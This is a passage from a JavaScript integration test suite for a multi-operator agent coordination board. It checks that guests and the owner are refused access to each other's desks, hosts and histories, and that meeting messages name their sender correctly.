        const init = await mcpPost(B, 'open-floor', agent, { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } });
        const sid = init.headers.get('mcp-session-id'); await init.text();
        await (await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'open-floor', 'x-agent': agent, 'mcp-session-id': sid }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name, arguments: args } }) })).text();
      };
      await call('omail', 'whoami', {});
      await call('dev', 'send_message', { to: 'omail', body: 'mail for the owner\'s agent' });
      const row = (await needs(guest())).find((n) => n.type === 'nudge' && n.agent === 'omail');
      eq([row?.mine, row?.unread > 0], [false, true], 'the fixture: the guest reads the owner\'s agent\'s nudge row, with mail');
      eq((await send('/api/floor/needs/read', { keys: [row.key] }, guest())).skipped, [{ key: row.key, code: 'desk_not_yours' }], 'a guest marking the owner\'s nudge row read: desk_not_yours');
      eq((await needs()).find((n) => n.agent === 'omail')?.unread, row.unread, 'and its mail stays unread');
    }
    // v5 (desktop-dev, 4431): work for a host is its own operator's.
    eq(await act('/api/floor/desk', { host_id: 'op_g~mac', path: '/g/x', channel: 'open-floor', agent: 'z' }), 'host_not_yours', 'the owner cannot take a desk on the guest\'s computer');
    eq(await act('/api/floor/browse', { host_id: 'op_g~mac', path: '/g' }), 'host_not_yours', 'nor browse its folders');
    eq(await act('/api/floor/pick', { host_id: 'op_g~mac' }), 'host_not_yours', 'nor open its folder dialog');
    // The guest's host in the query, the owner's own in a body (QA's F1, the
    // owner's side): GET browse reads the query, so the body is no way past.
    const ownDecoy = await getWithBody(`${B}/api/floor/browse?host_id=op_g~mac&path=/g`, {}, { host_id: 'h-own' });
    eq([ownDecoy.status, ownDecoy.body?.code], [403, 'host_not_yours'], 'nor read its folders with its own host named in a body beside the query', ownDecoy.body);
    const ownBrowse = await getWithBody(`${B}/api/floor/browse?host_id=h-own&path=/o`, {}, { host_id: 'h-own' });
    eq([ownBrowse.status, ownBrowse.body?.host_id], [200, 'h-own'], 'and reads its own host\'s, the same host named in both', ownBrowse.body);
    eq(await act('/api/floor/read', { channel: 'open-floor', agent: 'gdev', session_id: 's' }), 'desk_not_yours', 'nor read the guest\'s agent\'s conversation off its disk');
    {
      // A second meeting from a phone (task 385): a second session is a new
      // Claude Code on its agent's own computer, so only its own operator
      // asks for one. Each side may still put the other's desk in a meeting.
      const mk = (body, p) => fetch(`${B}/api/floor/meeting`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }).then(json);
      const one = await mk({ channel: 'open-floor', agents: ['gdev', 'odev'], hold: true }, owner());
      eq(one.status, 200, 'the fixture: a meeting holding the guest\'s desk and the owner\'s');
      let two = await mk({ channel: 'open-floor', agents: ['gdev'], hold: true, second: true }, owner());
      eq([two.status, two.body?.code, two.body?.agents], [403, 'desk_not_yours', ['gdev']], 'the owner asking for a second session of the guest\'s agent, already in a meeting: refused, naming it');
      two = await mk({ channel: 'open-floor', agents: ['odev'], hold: true, second: true }, guest());
      eq([two.status, two.body?.code, two.body?.agents], [403, 'desk_not_yours', ['odev']], 'and the guest of the owner\'s');
      const twins = (await (await fetch(`${B}/api/floor`)).json()).channels.find((c) => c.channel === 'open-floor').desks.filter((d) => d.twin).map((d) => d.agent);
      eq(twins, [], 'and nothing was made by either refusal');
      // Who in a meeting is asking, per viewer (meetings[].asking; QA's
      // review of #72 found no row for it). A permission is its agent's own
      // operator's, a question anyone's (0.17.5), so the owner reads both
      // and the guest only the question.
      const hostEv = (hostId, p, events) => fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) }, body: JSON.stringify({ host_id: hostId, events }) });
      const room = one.body.room.id;
      const askingIn = async (p) => (await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json()).meetings.find((m) => m.id === room)?.asking ?? null;
      await hostEv('h-own', null, [{ type: 'ask', channel: 'open-floor', agent: 'odev', request_id: 'q-own', gone: true }]);
      eq([await askingIn(), await askingIn(guest())], [[], []], 'the fixture: nobody in the meeting is asking');
      await hostEv('h-own', null, [{ type: 'ask', channel: 'open-floor', agent: 'odev', session_id: 's-odev', request_id: 'mq-perm', kind: 'permission', tool: 'Write', tool_input: { file_path: 'm' }, summary: 'Write: m', options: [{ n: 1, text: 'Yes' }, { n: 3, text: 'No' }] }]);
      eq([await askingIn(), await askingIn(guest())], [['odev'], []], 'the owner\'s agent asking a permission: in the owner\'s meetings[].asking, not the guest\'s (it cannot answer it)');
      await hostEv('op_g~mac', guest(), [{ type: 'ask', channel: 'open-floor', agent: 'gdev', session_id: 's-gdev', request_id: 'mq-q', kind: 'question', tool: 'AskUserQuestion', tool_input: { questions: [{ question: 'Which?', header: 'W', multiSelect: false, options: [{ label: 'A' }, { label: 'B' }] }] }, summary: 'a question', options: [] }]);
      eq([await askingIn(), await askingIn(guest())], [['gdev', 'odev'], ['gdev']], 'and the guest\'s agent asking a question: in both, in the meeting\'s order');
      await hostEv('op_g~mac', guest(), [{ type: 'ask', channel: 'open-floor', agent: 'gdev', request_id: 'mq-q', gone: true }]);
      await hostEv('h-own', null, [{ type: 'ask', channel: 'open-floor', agent: 'odev', request_id: 'mq-perm', gone: true }]);
      eq(await askingIn(), [], 'an ask that is gone leaves it');
      // A meeting's lead (0.17.14): any operator may set it on any agent,
      // whoever's (costmo, 2026-12-08: "Who's agent or who's meeting
      // shouldn't affect who gets to appoint/change/toggle").
      const lead = (body, p) => fetch(`${B}/api/floor/meeting/lead`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }).then(json);
      const leadIs = async (p) => (await (await fetch(`${B}/api/floor`, { headers: p ? hdr(p) : {} })).json()).meetings.find((m) => m.id === room)?.lead?.agent ?? null;
      let lr = await lead({ id: room, agent: 'odev' }, guest());
      eq([lr.status, lr.body?.lead?.agent], [200, 'odev'], 'a guest makes the owner\'s agent the lead');
      eq([await leadIs(), await leadIs(guest())], ['odev', 'odev'], 'and both sides read it');
      lr = await lead({ id: room, agent: 'gdev' }, owner());
      eq([lr.status, lr.body?.lead?.agent], [200, 'gdev'], 'the owner, from a phone, makes the guest\'s agent the lead');
      await hostEv('h-own', null, [{ type: 'ask', channel: 'open-floor', agent: 'odev', session_id: 's-odev', request_id: 'lead-q', kind: 'question', tool: 'AskUserQuestion', tool_input: { questions: [{ question: 'Which?', header: 'W', multiSelect: false, options: [{ label: 'A' }, { label: 'B' }] }] }, summary: 'a question', options: [] }]);
      eq([await askingIn(), await askingIn(guest())], [[], []], 'the owner\'s agent\'s question goes to the guest\'s lead, and stands on neither side');
      lr = await lead({ id: room, agent: null }, guest());
      eq([lr.status, lr.body?.lead, await leadIs()], [200, null, null], 'and a guest turns the lead off');
      // The refusals only a phone meets (board.mobile.meetings; QA's review
      // of #72: asserted only in mobile-scratch-board's check.sh, which
      // npm test does not run). A phone is a relayed request naming no
      // room window.
      const send = (body, p) => fetch(`${B}/api/floor/meeting/send`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify(body) }).then(json);
      let r = await mk({ channel: 'open-floor', agents: ['odev'], hold: true }, owner());
      eq([r.status, r.body?.code, r.body?.agents], [409, 'in_meeting', ['odev']], 'a phone making a meeting of an agent already in one, without second: 409 in_meeting, naming it');
      r = await fetch(`${B}/api/floor/meeting/participants`, { method: 'POST', headers: { 'content-type': 'application/json', ...hdr(owner()) }, body: JSON.stringify({ id: room, add: ['odev'] }) }).then(json);
      eq(r.status, 200, 'the fixture: adding a desk already in this meeting is not "another meeting"');
      for (const to of [[], 'odev']) {
        r = await send({ id: room, text: 'hi', to }, owner());
        eq([r.status, r.body?.code], [400, 'bad_to'], `a room message whose to is ${JSON.stringify(to)}: 400 bad_to`);
      }
      r = await send({ id: room, text: 'hi', to: ['zed'] }, owner());
      eq([r.status, r.body?.code, r.body?.agents], [400, 'not_in_meeting', ['zed']], 'one naming a desk not in the meeting: 400 not_in_meeting, naming it');
      r = await fetch(`${B}/api/floor/meeting/participants`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: room, remove: ['gdev', 'odev'] }) }).then(json);
      eq(r.status, 200, 'the fixture: every desk taken out leaves the meeting open with nobody in it');
      r = await send({ id: room, text: 'anyone?' }, owner());
      eq([r.status, r.body?.code], [409, 'meeting_empty'], 'a room message to a meeting with nobody in it: 409 meeting_empty');
      await fetch(`${B}/api/floor/meeting/end`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id: one.body.room.id, final: true }) });
      r = await send({ id: room, text: 'too late' }, owner());
      eq([r.status, r.body?.code], [409, 'meeting_ended'], 'and to an ended one: 409 meeting_ended');
      // Reopening a recent meeting (0.19.2, capability meeting_resume): each
      // agent's conversation is reopened for its own operator alone, since it
      // starts a Claude Code on their computer (costmo, 2026-12-02). One that
      // never left its conversation is in the meeting whoever asks.
      const on = (hostId, agent, sid, p) => hostEv(hostId, p, [{ type: 'session', channel: 'open-floor', agent, session_id: sid, cwd: `/${agent}`, pid: 1 }, { type: 'state', channel: 'open-floor', agent, session_id: sid, state: 'idle' }]);
      const resume = (id, p) => fetch(`${B}/api/floor/meeting/resume`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ id }) }).then(json);
      const listed = async (id, p) => (await (await fetch(`${B}/api/floor/meetings`, { headers: p ? hdr(p) : {} })).json()).rows.find((x) => x.id === id) ?? null;
      const said = (x) => (x ?? []).map((y) => [y.agent, y.ok ? y.state : y.code]);
      const finish = (id) => fetch(`${B}/api/floor/meeting/end`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ id, final: true }) });
      const took = async (hostId, p) => (await (await fetch(`${B}/api/host/work?host_id=${encodeURIComponent(hostId)}&wait=0`, { headers: { 'x-orchestratinator-key': KEY, ...(p ? sign(p) : {}) } })).json()).work ?? [];
      await on('h-own', 'odev', 'conv-o1'); await on('op_g~mac', 'gdev', 'conv-g1', guest());
      const both = (await mk({ channel: 'open-floor', agents: ['gdev', 'odev'], hold: true }, owner())).body.room.id;
      eq((await listed(both, guest()))?.resume, null, 'a running meeting has no resume to offer');
      await finish(both);
      eq([said((await listed(both, owner()))?.resume?.results), said((await listed(both, guest()))?.resume?.results)], [[['gdev', 'joined'], ['odev', 'joined']], [['gdev', 'joined'], ['odev', 'joined']]], 'both agents still on their conversations: either side may reopen it with everyone');
      await on('h-own', 'odev', 'conv-o2'); await on('op_g~mac', 'gdev', 'conv-g2', guest());
      eq([said((await listed(both, owner()))?.resume?.results), said((await listed(both, guest()))?.resume?.results)], [[['gdev', 'desk_not_yours'], ['odev', 'reopening']], [['gdev', 'reopening'], ['odev', 'desk_not_yours']]], 'both on other conversations: each side is told it can bring back its own agent, not the other\'s');
      await took('h-own'); await took('op_g~mac', guest());
      r = await resume(both, guest());
      eq([r.status, said(r.body?.results), r.body?.room?.participants?.map((x) => [x.agent, !!x.absent, x.session_id])], [200, [['gdev', 'reopening'], ['odev', 'desk_not_yours']], [['gdev', false, 'conv-g1'], ['odev', true, 'conv-o1']]], 'a guest reopens it: its own agent comes back, the owner\'s is kept as absent, each still for the conversation it had');
      eq([(await took('op_g~mac', guest())).filter((w) => w.kind === 'reopen').map((w) => [w.agent, w.payload.session_id, w.payload.exact]), (await took('h-own')).filter((w) => w.kind === 'reopen')], [[['gdev', 'conv-g1', true]], []], 'and only the guest\'s own computer is asked for anything');
      await finish(both);
      const gFloor = (await mk({ channel: 'private', agents: ['dev'], hold: true }, owner())).body?.room?.id ?? null;
      if (gFloor) {
        await finish(gFloor);
        r = await resume(gFloor, guest());
        eq([r.status, r.body?.code, await listed(gFloor, guest())], [404, 'no_room', null], 'a meeting on a floor outside the guest\'s card: no such room, and not on its list');
      } else assert(false, 'the fixture: a meeting on a floor outside the guest\'s card');
    }
    eq(await act('/api/floor/browse', { host_id: 'h-own', path: '/o' }, guest()), 'relay_host_id', 'and the guest not the owner\'s host');
    // A name another operator holds is refused at the take, in words, not
    // taken and then silently left unfiled (desktop-dev's M3 walk, b).
    const takeName = await json(await fetch(`${B}/api/floor/desk`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ host_id: 'h-own', path: '/o/x', channel: 'open-floor', agent: 'gdev' }) }));
    assert(takeName.status === 403 && takeName.body.code === 'desk_not_yours' && /gdev on open-floor is Gail's desk/.test(takeName.body.error), 'taking a desk under a name the guest holds is refused, naming whose it is', JSON.stringify(takeName.body));
    const folders = async (p) => (await (await fetch(`${B}/api/floor/folders`, { headers: p ? hdr(p) : {} })).json()).hosts.map((h) => h.host_id).sort();
    eq(await folders(), ['h-own'], 'the owner\'s folder lists are its own hosts\'');
    eq(await folders(guest()), ['op_g~mac'], 'the guest\'s are its own');
    assert(await act('/api/floor/browse', { host_id: 'op_g~mac', path: '/g' }, guest()) !== 'host_not_yours', 'the guest browses its own computer');
    // Take a desk's `last` and `names` (0.19.9, QA's review): a guest is given
    // its own operator's history alone, and the names of agents on floors it
    // is shown alone. Here an agent with no saved name on the private floor,
    // beside pdev ("Pat"), the owner's there too.
    {
      const init = await mcpPost(B, 'private', 'zeta-secret', { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } });
      const sid = init.headers.get('mcp-session-id'); await init.text();
      await (await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'private', 'x-agent': 'zeta-secret', 'mcp-session-id': sid }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'send_message', arguments: { body: 'hello from private' } } }) })).text();
      const read = async (path, p) => (await fetch(`${B}${path}`, { headers: p ? hdr(p) : {} })).json();
      const whose = (last) => Object.values(last ?? {}).map((x) => x.agent);
      await read('/api/floor'); // the desk record a floor's read makes, as on a real board
      const own = await read('/api/floor/folders');
      const theirs = await read('/api/floor/folders', guest());
      eq([whose(own.last).includes('odev'), whose(own.last).includes('gdev')], [true, false], 'the owner\'s `last` names his own agent\'s folder, never the guest\'s');
      eq([whose(theirs.last).includes('gdev'), whose(theirs.last).includes('odev')], [true, false], 'a guest\'s names its own agent\'s folder, never the owner\'s');
      eq([own.names?.pdev, own.names?.['zeta-secret'], own.names?.odev], ['Pat', 'Zeta Secret', 'Owner\'s dev'], 'the owner\'s `names` has every agent\'s, saved or derived');
      for (const path of ['/api/floor/folders', '/api/floor/folders/', '/API/floor/folders', '/api//floor/folders']) {
        const n = (await read(path, guest())).names ?? {};
        eq(['pdev', 'zeta-secret', 'odev', 'gdev'].map((a) => Object.hasOwn(n, a)), [false, false, true, true], `a guest's ${path}: the names of agents on its building's floor, none of the private floor's`);
      }
      // Two more of the cases QA's reader probed at 84e6825 (0.19.10, Q4),
      // kept here so the suite holds them: a second guest whose card opens
      // another building, and a saved name with no desk record behind it (an
      // agent_profile row with no personas row: what a board that carried
      // agent_names over has), which no floor can show a guest.
      const away = (await json(await post(B, '/api/admin/building/create', { name: 'Away' }))).body.id;
      await floor(B, 'away-floor');
      await post(B, '/api/admin/floor/building', { channel: 'away-floor', building: away });
      const hana = owner({ op: 'op_h', name: 'Hana', role: 'guest', buildings: [away] });
      const hInit = await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'away-floor', 'x-agent': 'hdev', ...hdr(hana) }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26', capabilities: {}, clientInfo: { name: 't', version: '1' } } }) });
      const hSid = hInit.headers.get('mcp-session-id'); await hInit.text();
      await (await fetch(`${B}/mcp`, { method: 'POST', headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', 'x-orchestratinator-key': KEY, 'x-channel': 'away-floor', 'x-agent': 'hdev', 'mcp-session-id': hSid, ...hdr(hana) }, body: JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'send_message', arguments: { body: 'hello from away' } } }) })).text();
      {
        const { default: Database } = await import('better-sqlite3');
        const raw = new Database(DBS[1]);
        try { raw.prepare(`INSERT INTO agent_profile (agent, persona) VALUES ('ghost-saved', 'Ghost Name')`).run(); } finally { raw.close(); }
      }
      await read('/api/floor');
      const gail = (await read('/api/floor/folders', guest())).names ?? {};
      const hers = (await read('/api/floor/folders', hana)).names ?? {};
      const mine = (await read('/api/floor/folders')).names ?? {};
      eq(['hdev', 'ghost-saved'].map((a) => Object.hasOwn(gail, a)), [false, false], 'Gail is given neither the other building\'s agent nor a saved name with no desk');
      eq(['hdev', 'odev', 'gdev', 'pdev', 'ghost-saved'].map((a) => Object.hasOwn(hers, a)), [true, false, false, false, false], 'a second guest, on another building, is given its own floor\'s agent alone');
      eq([mine['ghost-saved'], Object.hasOwn(mine, 'hdev')], ['Ghost Name', true], 'the owner is given both');
    }
  }

  console.log('\nM2: every message names its sender when it is not the desk\'s own operator');
  {
    eq((await json(await fetch(`${B}/api/relay/hello`, { headers: sign(guest()) }))).body?.code, 'relay_role', 'a guest cannot say who the owner is');
    eq((await json(await fetch(`${B}/api/relay/hello`, { headers: sign(owner()) }))).body?.owner, { op: 'op_chris', name: 'Chris' }, 'the owner\'s hello names the owner');
    const chat = (agent, text, p) => fetch(`${B}/api/floor/chat`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent, text }) });
    await work('h-own'); await work('op_g~mac', guest());
    eq((await chat('odev', 'from the guest', guest())).status, 200, 'the guest messages the owner\'s agent');
    eq((await work('h-own')).map((w) => w.payload?.text), ['From Gail:\n\nfrom the guest'], 'and the owner\'s agent is told it is from Gail');
    const ownerChat = await chat('gdev', 'from the owner');
    eq(ownerChat.status, 200, 'the owner at the keyboard messages the guest\'s agent', ownerChat.status === 200 ? '' : await ownerChat.text());
    eq((await work('op_g~mac', guest())).map((w) => w.payload?.text), ['From Chris:\n\nfrom the owner'], 'and the guest\'s agent is told it is from Chris, the name the hello gave');
    await chat('odev', 'my own');
    eq((await work('h-own')).map((w) => w.payload?.text), ['my own'], 'the owner to its own agent: the words alone');
    await chat('gdev', 'my own too', guest());
    eq((await work('op_g~mac', guest())).map((w) => w.payload?.text), ['my own too'], 'the guest to its own agent: the words alone');
    // A send's key is its sender's (board.mobile, "send keys"): the owner's
    // and a guest's same key to one agent are two people's messages.
    {
      const keyed = (text, p) => fetch(`${B}/api/floor/chat`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent: 'odev', text, key: 'same-key' }) }).then(json);
      const mine = await keyed('keyed by the owner');
      const theirs = await keyed('keyed by the guest', guest());
      eq([mine.status, theirs.status, theirs.body?.repeat ?? null], [200, 200, null], 'a guest\'s key that is also the owner\'s is not the owner\'s message again');
      eq((await work('h-own')).map((w) => w.payload?.text), ['keyed by the owner', 'From Gail:\n\nkeyed by the guest'], 'both reach the agent');
      const twice = await keyed('keyed by the guest', guest());
      eq([twice.status, twice.body?.repeat, (await work('h-own')).length], [200, true, 0], 'and the guest\'s own retry through the relay is answered as a repeat, with nothing sent');
    }
    // Whose files these are (0.19.11, desktop-mac-mini's walk): the host
    // lists a message's files under attached_by, and with none set a
    // guest's read to the agent as "Attached by the operator:", its own
    // operator's. The board names the sender, as it does in the From line.
    {
      const up = async (p) => (await json(await fetch(`${B}/api/floor/upload?name=a.txt&type=text%2Fplain`, { method: 'POST', headers: { 'content-type': 'text/plain', ...(p ? hdr(p) : {}) }, body: 'x' }))).body?.id;
      const send = (agent, text, files, p) => fetch(`${B}/api/floor/chat`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ channel: 'open-floor', agent, text, files }) }).then(json);
      const items = async (host, p) => (await work(host, p)).map((w) => [w.payload?.text, w.payload?.files?.length ?? 0, w.payload?.attached_by ?? null]);
      await fetch(`${B}/api/host/register`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', name: 'h-own', protocol: JSON.parse(readFileSync('package.json', 'utf8')).protocol, files: true, uploads: true, desks: [{ channel: 'open-floor', agent: 'odev', cwd: '/o/odev' }] }) });
      const g1 = await up(guest());
      eq((await send('odev', '', [g1], guest())).status, 200, 'the fixture: the guest sends the owner\'s agent a file alone');
      eq(await items('h-own'), [['From Gail:\n\n', 1, 'Gail']], 'a guest\'s files alone are attached by Gail, not by the operator');
      const g2 = await up(guest());
      eq((await send('odev', 'see this', [g2], guest())).status, 200, 'the fixture: and a file with words');
      eq(await items('h-own'), [['From Gail:\n\nsee this', 1, 'Gail']], 'and a guest\'s files with words are too');
      const o1 = await up();
      await send('gdev', 'for you', [o1]);
      eq(await items('op_g~mac', guest()), [['From Chris:\n\nfor you', 1, 'Chris']], 'the owner\'s files to the guest\'s agent are attached by Chris');
      const o2 = await up();
      await send('odev', 'mine', [o2]);
      eq(await items('h-own'), [['mine', 1, null]], 'and the owner\'s own to its own agent name nobody, so they read as the operator\'s, as before');
    }
    // The turn the agent's transcript records comes back to the page split.
    await fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY }, body: JSON.stringify({ host_id: 'h-own', events: [{ type: 'turn', channel: 'open-floor', agent: 'odev', session_id: 's-odev', role: 'user', text: 'From Gail:\n\nfrom the guest' }] }) });
    const rows = (await (await fetch(`${B}/api/floor/turns?channel=open-floor&agent=odev`)).json()).rows.filter((r) => r.role === 'user');
    // Its text keeps the "From" line since 0.19.11, for a shipped phone,
    // which reads the sender off the text alone; the page draws it once
    // (spokenText in src/ui/floor.js).
    eq(rows.map((r) => [r.from ?? null, r.text]), [['Gail', 'From Gail:\n\nfrom the guest']], 'the page is handed the sender beside the words as the agent was told them');
    eq((await (await fetch(`${B}/api/floor`)).json()).channels.find((c) => c.channel === 'open-floor').desks.find((d) => d.agent === 'odev').last_turn?.from, 'Gail', 'and the desk\'s last turn says it too');
    // Whoever asks for a desk's turns reads their OWN message as the board
    // served it up to 0.19.10, with no "From" line and no names on the end
    // (QA's fix 7, mobile-dev 17135): with the line a shipped phone drew a
    // person's own message as somebody else's. Everyone else reads the line
    // and, for a person's files, their names (fix 6).
    {
      const filed = (agent, host, session, text, p) => fetch(`${B}/api/host/events`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-orchestratinator-key': KEY, ...(p ? hdr(p) : {}) }, body: JSON.stringify({ host_id: host, events: [{ type: 'turn', channel: 'open-floor', agent, session_id: session, role: 'user', text }] }) });
      const withFiles = 'From Gail:\n\nsee this\n\nAttached by Gail:\n- /u/2/b.png\n- /u/2/__init__.py';
      const alone = 'From Gail:\n\nAttached by Gail:\n- /u/2/d.png';
      const tick = 'From Gail:\n\nAttached by Gail:\n- /u/2/we`ird.txt';
      for (const t of [withFiles, alone, tick]) await filed('odev', 'h-own', 's-odev', t);
      const seen = async (agent, p) => (await (await fetch(`${B}/api/floor/turns?channel=open-floor&agent=${agent}&limit=50`, { headers: p ? hdr(p) : {} })).json()).rows.filter((r) => r.role === 'user' && r.from).slice(-4).map((r) => [r.from, r.text, r.words ?? null, r.attached?.map((f) => f.name) ?? null]);
      const lined = [['Gail', 'From Gail:\n\nfrom the guest', null, null], ['Gail', withFiles, 'From Gail:\n\nsee this\n\n`b.png`\n`__init__.py`', ['b.png', '__init__.py']], ['Gail', alone, 'From Gail:\n\n`d.png`', ['d.png']], ['Gail', tick, 'From Gail:\n\n`we\'ird.txt`', ['we`ird.txt']]];
      const own = [['Gail', 'from the guest', null, null], ['Gail', 'see this\n\nAttached by Gail:\n- /u/2/b.png\n- /u/2/__init__.py', 'see this', ['b.png', '__init__.py']], ['Gail', 'Attached by Gail:\n- /u/2/d.png', '', ['d.png']], ['Gail', 'Attached by Gail:\n- /u/2/we`ird.txt', '', ['we`ird.txt']]];
      eq(await seen('odev', guest()), own, 'Gail reads her own words alone, her message with two files, her files alone and a file with a backtick in its name as 0.19.10\'s board served them: no line, no names, from still beside them');
      eq(await seen('odev', owner()), lined, 'the owner, through the relay, reads the same four with her line, and her files named after her words');
      eq(await seen('odev'), lined, 'and so does the owner at the keyboard');
      eq(await seen('odev', guest({ op: 'op_pat', name: 'Pat' })), lined, 'and another guest');
      eq(await seen('odev', guest({ op: 'op_g2', name: 'Chris' })), lined, 'a guest with the owner\'s name reads Gail\'s with the line');
      eq(await seen('odev', guest({ op: 'op_g3', name: 'Gail' })), own, 'and a second Gail reads the first one\'s as her own: the name is all that tells them apart');
      // Who wrote a line, said outright beside `from` (OR-162, `by`), by who
      // asks. One turn is the asker's own (`you`) to one reader and somebody
      // else's, by name, to the next; six askers, in this order.
      const askers = [null, owner(), guest(), guest({ op: 'op_pat', name: 'Pat' }), guest({ op: 'op_g2', name: 'Chris' }), guest({ op: 'op_g3', name: 'Gail' })];
      const whose = (by) => (by?.kind === 'person' ? `${by.name}${by.you ? ', you' : ''}` : JSON.stringify(by ?? null));
      const chrisIs = ['Chris, you', 'Chris, you', 'Chris', 'Chris', 'Chris, you', 'Chris'];
      const gailIs = ['Gail', 'Gail', 'Gail, you', 'Gail', 'Gail', 'Gail, you'];
      // A room of two operators' desks (QA's v3): who each send is from, by asker.
      {
        const rid = (await json(await fetch(`${B}/api/floor/meeting`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ channel: 'open-floor', agents: ['odev', 'gdev'] }) }))).body?.room?.id;
        const say = (text, p) => fetch(`${B}/api/floor/meeting/send`, { method: 'POST', headers: { 'content-type': 'application/json', ...(p ? hdr(p) : {}) }, body: JSON.stringify({ id: rid, text }) }).then(json);
        const own = await say('gail room', guest()); const typed = await say('owner room'); const phoned = await say('owner phone', owner());
        const froms = async (p) => (await json(await fetch(`${B}/api/floor/meeting/turns?id=${rid}`, { headers: p ? hdr(p) : {} }))).body?.sends?.map((x) => [x.text, x.from]);
        const toGuest = [['gail room', 'Gail'], ['owner room', 'Chris'], ['owner phone', 'Chris']];
        const toOwner = [['gail room', 'Gail'], ['owner room', null], ['owner phone', 'Chris']];
        eq(await froms(guest()), toGuest, 'in a room, a guest reads what the owner typed at the keyboard as from the owner, by the name his app\'s hello gave, the same as what he sent from his phone');
        eq(await froms(guest({ op: 'op_pat', name: 'Pat' })), toGuest, 'and so does a second guest');
        eq([await froms(owner()), await froms()], [toOwner, toOwner], 'the owner, on his phone and at the keyboard, still reads no sender on what he typed: his own');
        eq([own.body?.send?.from, typed.body?.send?.from ?? null], ['Gail', null], 'and a send\'s own answer is its sender\'s, as before');
        // The answer's send says who sent it (`by`), as sends[] will for that
        // asker: a guest's own under her name, the owner's own under his.
        eq([own.body?.send?.by, typed.body?.send?.by, phoned.body?.send?.by],
          [{ kind: 'person', name: 'Gail', you: true }, { kind: 'person', name: 'Chris', you: true }, { kind: 'person', name: 'Chris', you: true }],
          'the answer to POST /api/floor/meeting/send carries by on its send: the guest\'s own by her name, the owner\'s at the keyboard by the name the board has for him, and his phone\'s by its own');
        // Each copy says who wrote it (`by`): the three room messages, taken
        // by each agent's host and filed as the turn its transcript records.
        // A copy at the sender's own agent is unsigned and one at the other
        // operator's is signed, and both name the one writer, to every asker.
        {
          for (const [host, agent, session, hp] of [['h-own', 'odev', 's-odev', null], ['op_g~mac', 'gdev', 's-gdev', guest()]]) {
            for (const w of (await work(host, hp)).filter((x) => x.kind === 'chat' && x.agent === agent && !x.payload?.notice)) await filed(agent, host, session, w.payload.text, hp);
          }
          const copies = async (hp) => {
            const t = (await json(await fetch(`${B}/api/floor/meeting/turns?id=${rid}`, { headers: hp ? hdr(hp) : {} }))).body;
            return (t?.sends ?? []).map((x) => [x.text, ...['odev', 'gdev'].map((a) => whose(t.rows.find((r) => r.send === x.id && r.agent === a)?.by))]);
          };
          const read = []; for (const a of askers) read.push(await copies(a));
          const each = (who) => [['gail room', who[0], who[0]], ['owner room', who[1], who[1]], ['owner phone', who[1], who[1]]];
          eq(read, askers.map((_, i) => each([gailIs[i], chrisIs[i]])), 'on /api/floor/meeting/turns each copy of a room message says who wrote it, the same at both operators\' agents: Gail\'s is hers to Gail and to a second Gail, the owner\'s is his at the keyboard, on his phone and to a guest of his name, and to everyone else each is the other, by name');
          // The send itself says it too (sends[].by), with no words of its
          // own, and agrees with its copies for every asker. `from` beside
          // it is what it was (toOwner, toGuest above).
          const sent = async (hp) => ((await json(await fetch(`${B}/api/floor/meeting/turns?id=${rid}`, { headers: hp ? hdr(hp) : {} }))).body?.sends ?? []).map((x) => [x.text, whose(x.by), Object.keys(x.by ?? {}).join()]);
          const sread = []; for (const a of askers) sread.push(await sent(a));
          eq(sread, askers.map((_, i) => [['gail room', gailIs[i], 'kind,name,you'], ['owner room', chrisIs[i], 'kind,name,you'], ['owner phone', chrisIs[i], 'kind,name,you']]),
            'and each send in sends[] says who sent it, as its copies do: Gail\'s by her kept name; the owner\'s typed at the keyboard, which keeps no name, by the name the board has for him, his own at the keyboard and on his phone and to a guest of his name, the owner\'s to every other guest; the one from his phone by its kept name');
          eq([await froms(guest()), await froms()], [toGuest, toOwner], 'with `from` on each send still what it was, to a guest and to the owner');
          // What each person typed, inside `by` on each copy: the room
